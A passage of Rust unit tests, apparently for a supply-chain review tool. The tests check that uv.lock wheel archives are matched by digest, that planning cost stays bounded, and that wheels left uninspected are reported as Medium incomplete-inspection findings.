                b.insert_artifact_archive_for(&req, &format!("wheel:{f}"), vec![0]);
            }
            let (plan_len, ops) = plan_ops(|| {
                let arts = b.artifact_archives(&req);
                archive_targets(&node, None, &arts).targets.len()
            });
            assert_eq!(plan_len, MAX_ARCHIVES_PER_PACKAGE);
            assert!(
                ops <= 16 * n as u64,
                "bundle planning over {n} artifacts took {ops} comparisons (quadratic?)"
            );

            // Registry metadata listing the files under other keys, matched by digest.
            let mut meta = RegistryPackageMeta::default();
            for (i, (_, sha)) in wheels.iter().enumerate() {
                let k = format!("wheel:mirror-{i}.whl");
                meta.checksums.insert(k.clone(), sha.clone());
                meta.artifact_urls.insert(
                    k,
                    format!("https://files.pythonhosted.org/packages/m{i}.whl"),
                );
            }
            let no_artifacts = EvidenceBundleProvider::new().artifact_archives(&req);
            let (plan_len, ops) = plan_ops(|| {
                archive_targets(&node, Some(&meta), &no_artifacts)
                    .targets
                    .len()
            });
            assert_eq!(plan_len, MAX_ARCHIVES_PER_PACKAGE);
            assert!(
                ops <= 16 * n as u64,
                "digest matching over {n} artifacts took {ops} comparisons (quadratic?)"
            );

            // No artifact-specific archives: the package-level archive is fetched once and
            // attributed by digest (hashed once), every other locked wheel is listed.
            let mut b = EvidenceBundleProvider::new();
            b.insert_archive(
                Ecosystem::Uv,
                "demo",
                "1.0.1",
                (n - 1).to_le_bytes().to_vec(),
            );
            let mut w = Vec::new();
            let (fetched, ops) = plan_ops(|| fetch_locked_archives(&b, &req, &node, None, &mut w));
            assert!(
                ops <= 16 * n as u64,
                "default attribution took {ops} comparisons"
            );
            assert_eq!(fetched.parts.len(), 1);
            assert_eq!(fetched.parts[0].0, format!("wheel:{}", wheels[n - 1].0));
            assert_eq!(fetched.gaps.len(), 1, "{:?}", fetched.gaps);
            assert!(
                fetched.gaps[0].contains(&format!("and {} more", n - 1 - MAX_LISTED_ARTIFACTS)),
                "{:?}",
                fetched.gaps
            );
        }

        // Beyond the candidate cap the work stays bounded and the rest is not inspected.
        let n = 3 * MAX_ARCHIVE_CANDIDATES;
        let (node, wheels) = many_wheel_node(n);
        let mut b = EvidenceBundleProvider::new();
        for (f, _) in &wheels {
            b.insert_artifact_archive_for(&req, &format!("wheel:{f}"), vec![0]);
        }
        let (plan, ops) = plan_ops(|| {
            let arts = b.artifact_archives(&req);
            assert_eq!(arts.len(), MAX_ARCHIVE_CANDIDATES);
            archive_targets(&node, None, &arts)
        });
        assert!(
            ops <= 8 * MAX_ARCHIVE_CANDIDATES as u64,
            "planning {n} artifacts took {ops} comparisons"
        );
        assert_eq!(plan.total, n);
        assert_eq!(plan.overflow, n - MAX_ARCHIVE_CANDIDATES);
        assert_eq!(plan.targets.len(), MAX_ARCHIVES_PER_PACKAGE);
        let accounted = plan.targets.iter().map(|t| t.covers).sum::<usize>()
            + plan.default_for.len()
            + plan.skipped.len()
            + plan.unmatched.len()
            + plan.overflow;
        assert_eq!(accounted, n, "every locked artifact is accounted for");
    }

    const WA: &str = "cp312-cp312-manylinux_2_17_x86_64";
    const WB: &str = "cp312-cp312-macosx_11_0_arm64";

    /// uv.lock locking `demo@v` as wheels A and B; wheel A's digest is that of `a_bytes`.
    fn two_wheel_lock(v: &str, a_bytes: &[u8]) -> String {
        uv_wheels(
            v,
            &[
                (
                    format!("demo-{v}-{WA}.whl"),
                    hex::encode(Sha256::digest(a_bytes)),
                ),
                (
                    format!("demo-{v}-{WB}.whl"),
                    hex::encode(Sha256::digest(format!("{v}-b"))),
                ),
            ],
        )
    }

    #[test]
    fn uncovered_locked_wheels_are_not_collapsed_into_one_archive() {
        // The bundle has one package-level archive per version (wheel A's bytes) and no
        // per-artifact URLs: wheel B was never inspected and must be reported.
        let mut b = EvidenceBundleProvider::new();
        for v in ["1.0.0", "1.0.1"] {
            b.insert_metadata(Ecosystem::Uv, "demo", v, RegistryPackageMeta::default());
            b.insert_archive(Ecosystem::Uv, "demo", v, clean_wheel(v));
        }
        let r = run_uv(
            &two_wheel_lock("1.0.0", &clean_wheel("1.0.0")),
            &two_wheel_lock("1.0.1", &clean_wheel("1.0.1")),
            &b,
        );
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert_eq!(inc[0].severity, Severity::Medium);
        let ev = inc[0].evidence.join("\n");
        assert!(ev.contains(&format!("demo-1.0.1-{WB}.whl")), "{ev}");
        let listed = ev.rsplit("): ").next().unwrap();
        assert!(!listed.contains(WA), "wheel A was inspected: {ev}");
        assert_eq!(
            (
                r.archive_coverage.inspected,
                r.archive_coverage.not_inspected
            ),
            (1, 1),
            "{:?}",
            r.archive_coverage
        );
    }

    #[test]
    fn partial_bundle_coverage_is_a_medium_incomplete_finding() {
        let mut b = EvidenceBundleProvider::new();
        for v in ["1.0.0", "1.0.1"] {
            let req = EvidenceRequest::official(Ecosystem::Uv, "demo", v);
            b.insert_metadata_for(&req, RegistryPackageMeta::default());
            b.insert_artifact_archive_for(
                &req,
                &format!("wheel:demo-{v}-{WA}.whl"),
                clean_wheel(v),
            );
        }
        let r = run_uv(
            &two_wheel_lock("1.0.0", &clean_wheel("1.0.0")),
            &two_wheel_lock("1.0.1", &clean_wheel("1.0.1")),
            &b,
        );
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        let ev = inc[0].evidence.join("\n");
        assert!(ev.contains(&format!("demo-1.0.1-{WB}.whl")), "{ev}");
        assert!(!ev.contains(WA), "{ev}");
    }

    // A package-level archive that is the bytes of an already-covered wheel is not
    // coverage of the one remaining wheel (its digest does not match that wheel's hash).
    #[test]
    fn default_archive_of_a_covered_wheel_does_not_cover_another_wheel() {
        let mut b = EvidenceBundleProvider::new();
        for v in ["1.0.0", "1.0.1"] {
            let req = EvidenceRequest::official(Ecosystem::Uv, "demo", v);
            b.insert_metadata_for(&req, RegistryPackageMeta::default());
            b.insert_artifact_archive_for(
                &req,
                &format!("wheel:demo-{v}-{WA}.whl"),
                clean_wheel(v),
            );
            // The package-level archive is wheel A again.
            b.insert_archive(Ecosystem::Uv, "demo", v, clean_wheel(v));
        }
        let r = run_uv(
            &two_wheel_lock("1.0.0", &clean_wheel("1.0.0")),
            &two_wheel_lock("1.0.1", &clean_wheel("1.0.1")),
            &b,
        );
        assert_eq!(
            (
                r.archive_coverage.inspected,
                r.archive_coverage.not_inspected
            ),
            (1, 1),
            "{:?}",
            r.archive_coverage
        );
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert_eq!(inc[0].severity, Severity::Medium);
        let ev = inc[0].evidence.join("\n");
        assert!(ev.contains(&format!("demo-1.0.1-{WB}.whl")), "{ev}");

        // Control: a package-level archive that is wheel B covers wheel B.
        let mut b = EvidenceBundleProvider::new();
        let b_bytes = |v: &str| clean_wheel(&format!("{v}-b"));
        for v in ["1.0.0", "1.0.1"] {
            let req = EvidenceRequest::official(Ecosystem::Uv, "demo", v);
            b.insert_metadata_for(&req, RegistryPackageMeta::default());
            b.insert_artifact_archive_for(
                &req,
                &format!("wheel:demo-{v}-{WA}.whl"),
                clean_wheel(v),
            );
            b.insert_archive(Ecosystem::Uv, "demo", v, b_bytes(v));
        }
        let lock = |v: &str| {
            uv_wheels(
                v,
                &[
                    (
                        format!("demo-{v}-{WA}.whl"),
                        hex::encode(Sha256::digest(clean_wheel(v))),
                    ),
                    (
                        format!("demo-{v}-{WB}.whl"),
                        hex::encode(Sha256::digest(b_bytes(v))),
                    ),
                ],
            )
        };
        let r = run_uv(&lock("1.0.0"), &lock("1.0.1"), &b);
        assert!(incomplete_findings(&r).is_empty(), "{:#?}", r.findings);
        assert_eq!(r.archive_coverage.inspected, 2, "{:?}", r.archive_coverage);
    }

    // Archive presence comes from the bundle inventory. Per-artifact URLs exist and the
    // only stored archive is beyond the fetch cap: nothing is fetched, yet the bundle is not
    // metadata-only, and the cap gap must survive as a Medium incomplete-inspection finding.
    #[test]
    fn only_bundle_archive_beyond_the_cap_is_a_medium_incomplete_finding() {
        let mut b = EvidenceBundleProvider::new();
        let tags: Vec<String> = (0..10)
            .map(|i| format!("cp312-cp312-manylinux_2_{i}_x86_64"))
            .collect();
        let mut locks: Vec<Vec<(String, String)>> = Vec::new();
        for v in ["1.0.0", "1.0.1"] {
            let req = EvidenceRequest::official(Ecosystem::Uv, "demo", v);
            let mut meta = RegistryPackageMeta::default();
            let mut locked = Vec::new();
            for t in &tags {
                let file = format!("demo-{v}-{t}.whl");
                let key = format!("wheel:{file}");
                let sha = hex::encode(Sha256::digest(clean_wheel(t)));
                meta.checksums.insert(key.clone(), sha.clone());
                meta.artifact_urls.insert(
                    key,
                    format!("https://files.pythonhosted.org/packages/{file}"),
                );
                locked.push((file, sha));
            }
            b.insert_metadata_for(&req, meta);
            let last = tags.last().unwrap();
            b.insert_artifact_archive_for(
                &req,
                &format!("wheel:demo-{v}-{last}.whl"),
                clean_wheel(last),
            );
            locks.push(locked);
        }
        let r = run_uv(
            &uv_wheels("1.0.0", &locks[0]),
            &uv_wheels("1.0.1", &locks[1]),
            &b,
        );
        let inc = incomplete_findings(&r);
        assert_eq!(inc.len(), 1, "{:#?} / {:?}", r.findings, r.warnings);
        assert_eq!(inc[0].severity, Severity::Medium);
        let ev = inc[0].evidence.join("\n");
        assert!(ev.contains("inspection limit"), "{ev}");
        assert!(ev.contains("not in the evidence bundle"), "{ev}");
        assert_eq!(
            r.archive_coverage,
            crate::model::ArchiveCoverage {
                inspected: 0,
                not_inspected: 10,
                packages_without_archives: 0,
            }
        );
        assert!(
            !r.warnings
                .iter()
                .any(|w| w.contains("no archive for this package version")),
            "{:?}",
            r.warnings
        );
    }
}
